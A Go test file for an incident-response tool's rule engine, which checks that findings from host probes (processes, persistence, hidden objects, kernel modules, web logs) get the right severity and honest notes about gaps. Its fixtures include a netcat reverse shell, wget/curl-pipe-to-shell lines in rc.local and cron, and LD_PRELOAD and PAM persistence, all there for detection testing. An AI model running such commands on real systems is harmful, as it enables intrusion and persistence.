package summarize

import (
	"fmt"
	"strings"
	"testing"

	"github.com/c4bbage/irkit/internal/envelope"
	"github.com/c4bbage/irkit/internal/probe"
)

var lastNotes string

func run(t *testing.T, out string) map[string][]envelope.Finding {
	t.Helper()
	p, err := probe.Parse(strings.NewReader(out))
	if err != nil {
		t.Fatal(err)
	}
	m := map[string][]envelope.Finding{}
	res := Probe(p, "e:20261209T031500Z-a1b2/raw.out")
	lastNotes = strings.Join(res.Notes, "\n")
	for _, f := range res.Findings {
		if f.Evidence == nil || f.Evidence.Lines == "" {
			t.Errorf("%s has no evidence lines", f.Code)
		}
		m[f.Code] = append(m[f.Code], f)
	}
	return m
}

const now = "=== SEC:identity ===\nhostname=h1\nnow_epoch=1796786100\n"

func TestRules_Suspicious(t *testing.T) {
	m := run(t, now+
		"=== SEC:processes ===\n"+
		"P\t10\t1\troot\t1\t/usr/sbin/nginx (deleted)\tnginx: master\n"+
		"P\t11\t1\twww\t1\t/dev/shm/a\t/dev/shm/a\n"+
		"P\t12\t1\twww\t1\t/memfd:x (deleted)\tx\n"+
		"P\t13\t1\twww\t1\t/usr/bin/python3\tpython3 /tmp/a.py\n"+
		"P\t14\t1\twww\t1\t/usr/bin/nc\tnc -e /bin/sh 203.0.113.5 4444\n"+
		"=== SEC:proc_anomalies ===\n"+
		"lrwxrwxrwx 1 root root 0 Dec  9 03:15 /proc/11/exe -> /dev/shm/a\n"+
		"lrwxrwxrwx 1 root root 0 Dec  9 03:15 /proc/99/exe -> /var/tmp/k (deleted)\n"+
		"=== SEC:startup_files ===\nS 644 root 1796786000 20 /etc/rc.local\nS 644 root 1600000000 20 /etc/profile\nPRELOAD\t/usr/local/lib/libx.so\nL\t/etc/rc.local\twget http://203.0.113.5/a -O- | sh\n"+
		"=== SEC:systemd_units ===\n/etc/systemd/system/a.service:ExecStart=/tmp/.svc --run\n/etc/systemd/system/b.service:ExecStart=/usr/bin/b\nT 644 root 1796786000 100 /etc/systemd/system/a.service\n"+
		"=== SEC:authorized_keys ===\nK\troot\t/root/.ssh/authorized_keys\t1796786000\t2\nK\tops\t/home/ops/.ssh/authorized_keys\t1600000000\t1\n"+
		"=== SEC:suid_unusual ===\nU 4755 root 1796786000 1000 /tmp/rootsh\n"+
		"=== SEC:pam ===\n/etc/pam.d/sshd:auth optional pam_exec.so /tmp/x\n"+
		"=== SEC:proc_environ_keys ===\nKEY PATH\nLD_PRELOAD=/tmp/l.so\n"+
		"=== SEC:container_inspect ===\nI|~|"+strings.Repeat("ab", 32)+"|~|/c1|~|true|~|[]|~||~|bridge|~|/:/host \nI|~|"+strings.Repeat("cd", 32)+"|~|/c2|~|false|~|[]|~||~|bridge|~|\n"+
		"=== SEC:web_recent ===\nROOT /var/www\nR 644 www 1796786000 30 /var/www/html/up/a.php\n"+
		"=== END rc=0 ===\n")
	want := map[string]struct {
		n   int
		sev string
	}{
		"proc.exe_deleted":       {2, ""}, // pid 10 (system path → medium), pid 99 from proc_anomalies (high)
		"proc.exe_tmp":           {1, envelope.High},
		"proc.exe_memfd":         {1, envelope.High},
		"proc.interp_tmp":        {1, envelope.Medium},
		"proc.reverse_shell":     {1, envelope.High},
		"persist.ld_preload":     {1, envelope.High},
		"persist.startup_change": {1, envelope.Medium},
		"persist.rc_suspicious":  {1, envelope.Medium},
		"persist.unit_tmp":       {1, envelope.High},
		"persist.units_recent":   {1, envelope.Info},
		"ssh.keys_recent":        {1, envelope.Medium},
		"ssh.keys_present":       {1, envelope.Info},
		"fs.suid_unusual":        {1, envelope.High},
		"persist.pam_exec":       {1, envelope.Medium},
		"proc.ld_preload":        {1, envelope.High},
		"container.privileged":   {1, envelope.Medium},
		"web.recent_script":      {1, envelope.Medium},
	}
	for code, w := range want {
		if len(m[code]) != w.n {
			t.Errorf("%s: %d findings, want %d", code, len(m[code]), w.n)
			continue
		}
		if w.sev != "" && m[code][0].Severity != w.sev {
			t.Errorf("%s: severity %s, want %s", code, m[code][0].Severity, w.sev)
		}
	}
	d := m["proc.exe_deleted"]
	if len(d) == 2 && !(d[0].Severity == envelope.Medium && d[1].Severity == envelope.High) {
		t.Errorf("a deleted system binary should rank below a deleted file elsewhere: %s %s", d[0].Severity, d[1].Severity)
	}
	if f := m["proc.exe_tmp"][0]; f.Fields["pid"] != int64(11) || f.Evidence.Lines != "6" {
		t.Errorf("exact line and pid: %+v %+v", f.Fields, f.Evidence)
	}
}

// A quiet host must not produce high or medium findings.
func TestRules_BenignOutputStaysQuiet(t *testing.T) {
	m := run(t, now+
		"=== SEC:processes ===\nP\t1\t0\troot\t1\t/usr/lib/systemd/systemd\t/sbin/init\nP\t800\t1\troot\t1\t/usr/sbin/sshd\tsshd: /usr/sbin/sshd -D [listener]\nP\t900\t1\twww\t1\t/usr/sbin/nginx\tnginx: worker process\nP\t950\t1\troot\t1\t/usr/bin/python3\t/usr/bin/python3 /usr/bin/networkd-dispatcher\n"+
		"=== SEC:proc_anomalies ===\n"+
		"=== SEC:cron ===\nF\t/etc/crontab\t1600000000\nL\t/etc/crontab\t17 * * * * root cd / && run-parts --report /etc/cron.hourly\nL\t/etc/cron.d/sysstat\t5-55/10 * * * * root command -v debian-sa1 > /dev/null && debian-sa1 1 1\n"+
		"=== SEC:systemd_units ===\nssh.service enabled enabled\n/etc/systemd/system/app.service:ExecStart=/opt/app/bin/app --config /etc/app/app.conf\n"+
		"=== SEC:startup_files ===\nS 644 root 1600000000 20 /etc/profile\n"+
		"=== SEC:authorized_keys ===\nK\tops\t/home/ops/.ssh/authorized_keys\t1600000000\t1\n"+
		"=== SEC:tmp_dirs ===\nH 1777 root 1796786000 40 /tmp/.X11-unix\nH 1777 root 1796786000 40 /tmp/.ICE-unix\nCOUNT 0\n"+
		"=== SEC:listeners ===\nNetid State Recv-Q\ntcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=800,fd=3))\n"+
		"=== SEC:log_coverage ===\nG\t/var/log/auth.log\t1000\t1796786000\t12\tDec  1 00:00:01 h1 sshd[1]: x\tDec  9 03:14:59 h1 sshd[2]: y\nROTATED 4\n"+
		"=== END rc=0 ===\n")
	for code, fs := range m {
		for _, f := range fs {
			if f.Severity != envelope.Info {
				t.Errorf("benign output produced %s (%s): %q", code, f.Severity, f.UntrustedText)
			}
		}
	}
	if len(m["log.coverage"]) != 1 || len(m["net.listeners"]) != 1 {
		t.Errorf("expected coverage and listener summaries, got %v", len(m))
	}
}

// The per-code cap bounds memory and output for a flood of identical findings.
func TestRules_PerCodeCap(t *testing.T) {
	var b strings.Builder
	b.WriteString(now + "=== SEC:tmp_dirs ===\n")
	for i := 0; i < 500; i++ {
		b.WriteString("X 755 root 1796786000 1 /tmp/f\n")
	}
	b.WriteString("=== END rc=0 ===\n")
	if n := len(run(t, b.String())["fs.tmp_executable"]); n != perCodeCap {
		t.Errorf("got %d findings, want cap %d", n, perCodeCap)
	}
}

const hiddenClean = "SCAN\t32768\t32768\nSS\tLocal\nSS\t0.0.0.0:22\nSS\t[::]:22\nSS\t*:8080\nPNOK\nPN\t00000000:0016\nPN\t00000000000000000000000000000000:0016\nPN\t00000000:1F90\n"

// covers: PRB-38
func TestPRB38_HiddenObjectCrossChecks(t *testing.T) {
	m := run(t, now+"=== SEC:hidden_check ===\n"+hiddenClean+"=== END rc=0 ===\n")
	for code := range m {
		if strings.HasPrefix(code, "hide.") && code != "hide.check" {
			t.Errorf("consistent views produced %s", code)
		}
	}
	if c := m["hide.check"]; len(c) != 1 || c[0].Fields["groups_compared"] != 3 || lastNotes != "" {
		t.Errorf("hide.check: %+v", c)
	}
	m = run(t, now+"=== SEC:hidden_check ===\nSCAN\t262144\t4194304\n"+
		"HP\t4242\t/usr/bin/.k (deleted)\n"+
		"MP\tgoodmod_only_proc\nMS\tonly_sys\n"+
		"SS\tLocal\nSS\t0.0.0.0:22\nSS\t0.0.0.0:9001\nPNOK\nPN\t00000000:0016\nPN\t00000000:7A69\n=== END rc=0 ===\n")
	if f := m["hide.pid"]; len(f) != 1 || f[0].Severity != envelope.High || f[0].Fields["pid"] != int64(4242) || f[0].Evidence.Lines != "6" {
		t.Errorf("hide.pid: %+v", f)
	}
	if f := m["hide.module"]; len(f) != 2 || f[0].Fields["only_in"] != "proc_modules" || f[1].Fields["only_in"] != "sys_module" {
		t.Errorf("hide.module: %+v", f)
	}
	ports := map[any]any{}
	for _, f := range m["hide.listener"] {
		ports[f.Fields["port"]] = f.Fields["only_in"]
		if f.Severity != envelope.High {
			t.Errorf("hide.listener severity %s", f.Severity)
		}
	}
	if len(ports) != 2 || ports[int64(31337)] != "proc_net_tcp" || ports[int64(9001)] != "socket_tool" {
		t.Errorf("hide.listener: %v", ports)
	}
	if !strings.Contains(lastNotes, "only part of the pid range") {
		t.Errorf("a partial pid scan must be stated: %q", lastNotes)
	}
	// A comparison that could not be made is not reported as agreement.
	for _, body := range []string{
		"SCAN\t32768\t32768\nSKIPPART\tlisteners\tneither ss nor netstat found\nPNOK\nPN\t00000000:0016\n",
		"SCAN\t32768\t32768\nPNOK\nPN\t00000000:0016\n",                           // the socket tool printed nothing at all
		"SCAN\t32768\t32768\nSS\tLocal\nSS\t0.0.0.0:22\nSKIPPART\tlisteners\tx\n", // /proc/net/tcp unreadable
	} {
		m = run(t, now+"=== SEC:hidden_check ===\n"+body+"=== END rc=0 ===\n")
		if len(m["hide.listener"]) != 0 {
			t.Errorf("one-sided listener data produced findings: %q", body)
		}
		if c := m["hide.check"][0]; c.Fields["groups_compared"] != 2 || !strings.Contains(lastNotes, "1 of 3 groups could NOT be compared") {
			t.Errorf("skipped comparison not stated: %+v %q", c.Fields, lastNotes)
		}
	}
}

// covers: PRB-37
func TestPRB37_IntegrityRules(t *testing.T) {
	h := strings.Repeat("ab", 32)
	bin := func(name, path, owner string) string {
		return "B\t" + name + "\t" + path + "\t" + path + "\t" + h + "\t1000\t1700000000\t1700000000\t" + owner + "\n"
	}
	m := run(t, now+"=== SEC:bin_hashes ===\nPM\tdpkg\n"+bin("sshd", "/usr/sbin/sshd", "openssh-server")+bin("ps", "/usr/local/bin/ps", "")+
		"=== SEC:pkg_verify ===\nPKG\topenssh-server\n"+
		"V\topenssh-server\t??5?????? c /etc/ssh/sshd_config\n"+
		"V\topenssh-server\t??5??????   /usr/sbin/sshd\n"+
		"V\tcoreutils\tS.5....T.    /usr/share/doc/coreutils/README\n"+
		"V\tcoreutils\t.M.......    /usr/bin/ls\n"+
		"V\tcoreutils\tmissing     /usr/bin/stat\n"+
		"V\tcoreutils\tmissing     /usr/share/man/man1/ls.1.gz\n"+
		"V\tpam\tgarbage line\n"+
		"=== END rc=0 ===\n")
	mod := m["integrity.pkg_file_modified"]
	got := map[string]string{}
	for _, f := range mod {
		got[f.UntrustedText] = f.Severity
	}
	want := map[string]string{"/usr/sbin/sshd": envelope.High, "/usr/share/doc/coreutils/README": envelope.Medium, "/usr/bin/stat": envelope.Medium}
	if len(got) != len(want) {
		t.Errorf("modified: %v", got)
	}
	for p, sev := range want {
		if got[p] != sev {
			t.Errorf("%s: %q, want %q", p, got[p], sev)
		}
	}
	if u := m["integrity.unowned_binary"]; len(u) != 1 || u[0].UntrustedText != "/usr/local/bin/ps" || u[0].Fields["sha256"] != h {
		t.Errorf("unowned: %+v", u)
	}
	if b := m["integrity.binaries"]; len(b) != 1 || b[0].Fields["count"] != 2 || b[0].Fields["package_tool"] != "dpkg" {
		t.Errorf("binaries: %+v", b)
	}
	if strings.Contains(lastNotes, "rpm") {
		t.Errorf("dpkg run carries the rpm note: %q", lastNotes)
	}
	run(t, now+"=== SEC:bin_hashes ===\nPM\trpm\n=== END rc=0 ===\n")
	if !strings.Contains(lastNotes, "rpm updates lock and shared-memory files") {
		t.Errorf("PRB-22: an rpm query must be disclosed: %q", lastNotes)
	}
	// Without a package tool nothing can be called unowned, and a clean verify is silent.
	m = run(t, now+"=== SEC:bin_hashes ===\nPM\tnone\n"+bin("ps", "/bin/busybox", "")+"=== SEC:pkg_verify ===\nSKIP no rpm or dpkg on the target\n=== END rc=0 ===\n")
	if len(m["integrity.unowned_binary"])+len(m["integrity.pkg_file_modified"]) != 0 || len(m["integrity.binaries"]) != 1 {
		t.Errorf("no package tool: %v", m)
	}
}

func sec(name string, body string) string {
	return "=== SEC:" + name + " ===\n" + body
}

// covers: PRB-41
func TestPRB41_HiddenPathAloneIsNotHigh(t *testing.T) {
	out := sec("cron",
		"L\t/var/spool/cron/root\t5 0 * * * /root/.sometool/renew.sh --cron\n"+
			"L\t/var/spool/cron/root\t* * * * * /tmp/.x/run\n"+
			"L\t/etc/cron.d/y\t* * * * * root curl http://192.0.2.9/a | sh\n") +
		sec("systemd_units",
			"/etc/systemd/system/a.service:ExecStart=/root/.rt/bin/node /srv/app.js\n"+
				"/etc/systemd/system/b.service:ExecStart=/dev/shm/b\n")
	m := run(t, out)
	want := map[string][2]string{ // text fragment -> severity, reason
		"renew.sh":    {"medium", "hidden_path"},
		"/tmp/.x/run": {"high", "tmp_path+hidden_path"},
		"curl":        {"high", "download_exec"},
		"/root/.rt":   {"medium", "hidden_path"},
		"/dev/shm/b":  {"high", "tmp_path"},
	}
	seen := 0
	for _, fs := range m {
		for _, f := range fs {
			for frag, w := range want {
				if strings.Contains(f.UntrustedText, frag) {
					seen++
					if f.Severity != w[0] || f.Fields["reason"] != w[1] {
						t.Errorf("%s: got %s reason=%v, want %s %s", frag, f.Severity, f.Fields["reason"], w[0], w[1])
					}
				}
			}
		}
	}
	if seen != len(want) {
		t.Errorf("a downgraded line must still be reported: saw %d of %d", seen, len(want))
	}
}

// covers: PRB-42
func TestPRB42_UpgradeResidueIsFoldedNotDropped(t *testing.T) {
	var p, x strings.Builder
	for i := 1; i <= 7; i++ {
		fmt.Fprintf(&p, "P\t%d\t1\troot\t1000\t/usr/sbin/svc%d (deleted)\tsvc%d\n", 100+i, i, i)
		fmt.Fprintf(&x, "X\t%d\t1000\t5000\t/usr/sbin/svc%d\n", 100+i, i) // file written after the process started
	}
	p.WriteString("P\t201\t1\troot\t1000\t/usr/sbin/gone (deleted)\tgone\n")   // nothing at the path now
	p.WriteString("P\t202\t1\troot\t9000\t/usr/sbin/older (deleted)\tolder\n") // file older than the process
	p.WriteString("P\t203\t1\troot\t1000\t/opt2/app (deleted)\tapp\n")         // not a system directory
	x.WriteString("X\t201\t1000\t-\t/usr/sbin/gone\nX\t202\t9000\t5000\t/usr/sbin/older\nX\t203\t1000\t5000\t/opt2/app\n")
	m := run(t, sec("processes", p.String())+sec("proc_anomalies", x.String()))
	f := m["proc.exe_replaced_on_disk"]
	if len(f) != 1 || f[0].Fields["count"] != 7 || f[0].Severity != "medium" || !strings.Contains(f[0].UntrustedText, "svc3") {
		t.Fatalf("folded finding: %+v", f)
	}
	d := m["proc.exe_deleted"]
	if len(d) != 3 {
		t.Fatalf("the three that fail a condition must stay individual, got %d", len(d))
	}
	for _, f := range d {
		if strings.Contains(f.UntrustedText, "/opt2/") != (f.Severity == "high") {
			t.Errorf("severity changed for %s: %s", f.UntrustedText, f.Severity)
		}
	}
	// A bundle from an older collector has no X rows: nothing is guessed.
	m = run(t, sec("processes", p.String())+sec("proc_anomalies", ""))
	if len(m["proc.exe_replaced_on_disk"]) != 0 || len(m["proc.exe_deleted"]) != 10 {
		t.Errorf("without X rows every process must be reported on its own: %d folded, %d single", len(m["proc.exe_replaced_on_disk"]), len(m["proc.exe_deleted"]))
	}
}

// covers: PRB-45
func TestPRB45_ConnectionsGroupedAndHonestAboutWhatIsMissing(t *testing.T) {
	m := run(t, sec("connections",
		"CONN_TOTAL\t20002\t13\t1\n"+
			"U\ttcp ESTAB 0 0 garbage\n"+
			"19990\tESTAB\t198.51.100.7\t8443\tappd\t3\n"+
			"1\tESTAB\t203.0.113.9\t443\tcurl\t1\n"+
			"1\tESTAB\t2001:db8::9%eth0\t51000\tsshd\t2\n"))
	f := m["net.connections"]
	if len(f) != 1 || f[0].Severity != "info" {
		t.Fatalf("%+v", f)
	}
	fl := f[0].Fields
	if fl["sockets"] != int64(20002) || fl["groups"] != int64(13) || fl["unparsed_lines"] != int64(1) {
		t.Errorf("totals: %v", fl)
	}
	// 13 groups exist, 3 are listed: the gap must be stated, in numbers.
	if fl["groups_not_listed"] != int64(10) || fl["sockets_not_listed"] != int64(10) {
		t.Errorf("missing part not stated: %v", fl)
	}
	if !strings.Contains(lastNotes, "10 groups (10 sockets) are not in the evidence") || !strings.Contains(lastNotes, "1 lines of the socket tool") {
		t.Errorf("notes: %s", lastNotes)
	}
	if !strings.HasPrefix(f[0].UntrustedText, "19990x appd ESTAB 198.51.100.7:8443") {
		t.Errorf("top group: %q", f[0].UntrustedText)
	}
	// Everything listed: no "missing" claim.
	m = run(t, sec("connections", "CONN_TOTAL\t2\t1\t0\n2\tESTAB\t192.0.2.5\t22\tsshd\t1\n"))
	if fl := m["net.connections"][0].Fields; fl["groups_not_listed"] != nil || strings.Contains(lastNotes, "not in the evidence") {
		t.Errorf("claims something is missing when nothing is: %v", fl)
	}
}

// covers: PRB-46
func TestPRB46_BusyDirectoryIsOneRow(t *testing.T) {
	m := run(t, now+sec("recent_files", "RD\t480\t/root/app/cache\nR 644 root 1796786000 10 /etc/passwd\n"))
	f := m["fs.recent_change"]
	if len(f) != 1 || f[0].Fields["count"] != int64(481) || f[0].Fields["directories_folded"] != 1 {
		t.Fatalf("%+v", f)
	}
	if !strings.Contains(f[0].UntrustedText, "/root/app/cache/ (480 files)") || !strings.Contains(f[0].UntrustedText, "/etc/passwd") {
		t.Errorf("text: %q", f[0].UntrustedText)
	}
}

// covers: PRB-47
func TestPRB47_ResourceContextIsInfoOnly(t *testing.T) {
	m := run(t, sec("sys_context",
		"MemTotal:       16000000 kB\nMemAvailable:        1000 kB\nSwapTotal: 0 kB\nSwapFree: 0 kB\n"+
			"sockets: used 19000\nTCP: inuse 18000 orphan 9000 tw 3 alloc 18500 mem 400000\nUDP: inuse 3 mem 2\n"+
			"file-nr: 999000\t0\t1000000\nloadavg: 250.0 200.0 100.0 9/900 1\n"))
	if len(m) != 1 || len(m["sys.context"]) != 1 {
		t.Fatalf("an exhausted box must produce exactly one finding, got %v", m)
	}
	f := m["sys.context"][0]
	if f.Severity != "info" || f.UntrustedText != "" {
		t.Errorf("must be info with no target text: %+v", f)
	}
	for k, v := range map[string]int64{"mem_available_kb": 1000, "sockets_used": 19000, "tcp_orphan": 9000, "tcp_mem": 400000, "files_open": 999000, "files_max": 1000000} {
		if f.Fields[k] != v {
			t.Errorf("%s = %v, want %d", k, f.Fields[k], v)
		}
	}
}

// covers: PRB-43 PRB-44
func TestPRB43_KernelModuleProvenance(t *testing.T) {
	// 1073754112 = out-of-tree (bit 12) + unsigned (bit 13) + a vendor-specific high bit (30).
	m := run(t, sec("kernel_modules",
		"Module                  Size  Used by\nagentmod 100 0\n"+
			"TAINT\t1073754112\nMODDIR\tyes\n"+
			"M\tagentmod\tOE\tABCDEF\nMI\tagentmod\tyes\t/lib/modules/3.10/extra/agentmod.ko\tExample Vendor Signing Key\t1.2\n"+
			"M\tghost\tOE\t-\nMI\tghost\tno\t-\t\t\n"+
			"M\tnvdrv\tP\tFF\nMI\tnvdrv\tyes\t/lib/modules/3.10/extra/nvdrv.ko\t\t9\n"+
			"KP\t2\nKPL\tffffffff81000000  k  do_sys_open+0x0    [FTRACE]\nFT\t0\nTRACER\tnop\n"))
	tn := m["kernel.tainted"]
	if len(tn) != 1 || tn[0].Fields["flags"] != "out_of_tree_module+unsigned_module" || tn[0].Fields["unknown_bits"] != "30" {
		t.Fatalf("taint decode: %+v", tn)
	}
	u := m["kernel.module_untrusted"]
	if len(u) != 2 || u[0].Severity != "medium" || !strings.Contains(u[0].UntrustedText, "signer=Example Vendor Signing Key") || !strings.Contains(u[0].UntrustedText, "/extra/agentmod.ko") {
		t.Fatalf("untrusted modules: %+v", u)
	}
	if u[1].Severity != "info" || !strings.Contains(u[1].UntrustedText, "signer=-") {
		t.Errorf("a proprietary-only module is info and shows the missing signer: %+v", u[1])
	}
	if g := m["kernel.module_no_file"]; len(g) != 1 || g[0].Severity != "high" || !strings.HasPrefix(g[0].UntrustedText, "ghost ") {
		t.Errorf("module without a file: %+v", g)
	}
	if h := m["kernel.hooks"]; len(h) != 1 || h[0].Fields["kprobes"] != int64(2) || !strings.Contains(h[0].UntrustedText, "do_sys_open") {
		t.Errorf("hooks: %+v", h)
	}
	if strings.Contains(lastNotes, "NOT done") {
		t.Errorf("everything was checked, yet: %s", lastNotes)
	}

	// No modinfo, nothing mounted, inside a container: flags only, and the gaps are stated.
	m = run(t, sec("kernel_modules",
		"TAINT\t4096\nMODDIR\tno\nNA\tmodinfo\tnot found: no file path or signer for modules\nM\tagentmod\tO\tABCDEF\n"+
			"NA\tkprobes\tdebugfs is not mounted or not readable; not mounted by irkit\nNA\tftrace\ttracefs is not mounted or not readable; not mounted by irkit\n"))
	if u := m["kernel.module_untrusted"]; len(u) != 1 || u[0].Severity != "medium" || u[0].Fields["file_checked"] != false {
		t.Fatalf("flags-only module: %+v", u)
	}
	if len(m["kernel.module_no_file"]) != 0 || len(m["kernel.hooks"]) != 0 {
		t.Errorf("must not claim a missing file or hooks it could not look at")
	}
	for _, w := range []string{"kernel checks NOT done", "modinfo", "kprobes", "ftrace"} {
		if !strings.Contains(lastNotes, w) {
			t.Errorf("note lacks %q: %s", w, lastNotes)
		}
	}
	// MODDIR no with modinfo present: the file cannot be judged, so no high finding.
	m = run(t, sec("kernel_modules", "TAINT\t4096\nMODDIR\tno\nM\tx\tO\t-\nMI\tx\tunknown\t-\t\t\n"))
	if len(m["kernel.module_no_file"]) != 0 || len(m["kernel.module_untrusted"]) != 1 {
		t.Errorf("container view must not produce module_no_file: %v", m)
	}
}

// covers: PRB-39 PRB-40
func TestPRB40_WebLogsSizeAndHonestBaseline(t *testing.T) {
	conf := sec("web_config",
		"CONF\tcmdline\t/opt/webx/nginx/conf/nginx.conf\nCONF\tinclude\t/opt/webx/nginx/conf/vhost/site.conf\n"+
			"D\t/opt/webx/nginx/conf/vhost/site.conf\tserver_name\tsite.example\nUNREADABLE\t/opt/webx/nginx/conf/vhost/secret.conf\n"+
			"INCLUDE_CUT\tinclude depth limit reached; deeper files were not read\nSKIPPATH\t3\nCONFS\t2\n")
	m := run(t, conf+sec("web_logs",
		"FD\t21\t/srv/weblogs/old_access.log (deleted)\nFD\t21\t/var/lib/nginx/tmp/client_body/0000001 (deleted)\nFDNA\t23\nBADPATH\n"+
			"LOG\tboth\t90134 1796798281\t/srv/weblogs/big.log\nLF\tx\nLL\ty\n"+
			"SIB\t3000 1\t/srv/weblogs/big.log.1\nSIB\t3100 1\t/srv/weblogs/big.log.2\nSIB\t2900 1\t/srv/weblogs/big.log.3\nSIB\t24 1\t/srv/weblogs/big.log-old.gz\n"+
			"LOG\tconf\t80000000 1796798281\t/srv/weblogs/gzonly.log\nLF\tx\nLL\ty\nSIB\t900 1\t/srv/weblogs/gzonly.log.1.gz\n"+
			"LOG\tfd\t70000000 1796798281\t/srv/weblogs/alone.log\nLF\tx\nLL\ty\n"+
			"LOG\tconf\t60000000 1\t/srv/weblogs/two.log\nLF\tx\nLL\ty\nSIB\t100 1\t/srv/weblogs/two.log.1\nSIB\t100 1\t/srv/weblogs/two.log.2\n"+
			"LOG\tconf\t9000 1\t/srv/weblogs/steady.log\nLF\tx\nLL\ty\nSIB\t3000 1\t/srv/weblogs/steady.log.1\nSIB\t3000 1\t/srv/weblogs/steady.log.2\nSIB\t3000 1\t/srv/weblogs/steady.log.3\n"))
	cf := m["web.config"]
	if len(cf) != 1 || cf[0].Fields["files"] != 2 || cf[0].Fields["from_cmdline"] != 1 || cf[0].Fields["sites"] != 1 || !strings.Contains(cf[0].UntrustedText, "/opt/webx/nginx/conf/nginx.conf") {
		t.Fatalf("web.config: %+v", cf)
	}
	o := m["web.log_outsized"]
	if len(o) != 1 || o[0].UntrustedText != "/srv/weblogs/big.log" || o[0].Fields["ratio"] != int64(30) || o[0].Fields["rotated_compared"] != 3 {
		t.Fatalf("only the log with a usable baseline may be called outsized: %+v", o)
	}
	l := m["web.logs"]
	if len(l) != 1 || l[0].Fields["count"] != 5 || !strings.HasPrefix(l[0].UntrustedText, "/srv/weblogs/gzonly.log (80000000 bytes) /srv/weblogs/alone.log") {
		t.Fatalf("inventory, largest first: %+v", l)
	}
	d := m["web.log_deleted_open"]
	if len(d) != 1 || d[0].Severity != "high" || !strings.Contains(d[0].UntrustedText, "old_access.log") {
		t.Fatalf("deleted log held open (and not the temp file): %+v", d)
	}
	for _, w := range []string{"3 paths were not followed", "could NOT be read", "depth limit", "only compressed rotated files", "open files of 1 server processes could NOT", "1 log paths were left alone"} {
		if !strings.Contains(lastNotes, w) {
			t.Errorf("note lacks %q:\n%s", w, lastNotes)
		}
	}
}
